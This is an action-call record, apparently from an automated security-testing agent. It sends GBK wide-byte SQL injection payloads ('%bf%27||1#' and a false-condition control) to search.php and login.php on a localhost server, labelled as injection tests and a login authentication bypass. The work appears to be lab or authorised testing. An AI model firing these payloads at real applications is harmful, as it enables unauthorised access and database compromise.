# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_gbk_true","params":{"https":"auto","packet":"POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\n\r\nusername=admin%bf%27%7c%7c1%23","timeout":10},"reason":"宽字节(GBK)注入测试：%bf%27 使转义反斜杠被吃掉","tool_name":"do_http_request"},{"identifier":"search_gbk_false","params":{"https":"auto","packet":"POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\n\r\nusername=admin%bf%27%7c%7c0%23","timeout":10},"reason":"宽字节恒假对照","tool_name":"do_http_request"},{"identifier":"login_gbk_true","params":{"https":"auto","packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 38\r\n\r\npassword=x\u0026username=admin%bf%27%7c%7c1%23","timeout":10},"reason":"login.php 宽字节注入认证绕过","tool_name":"do_http_request"}],"identifier":"wide_byte_injection"}
```

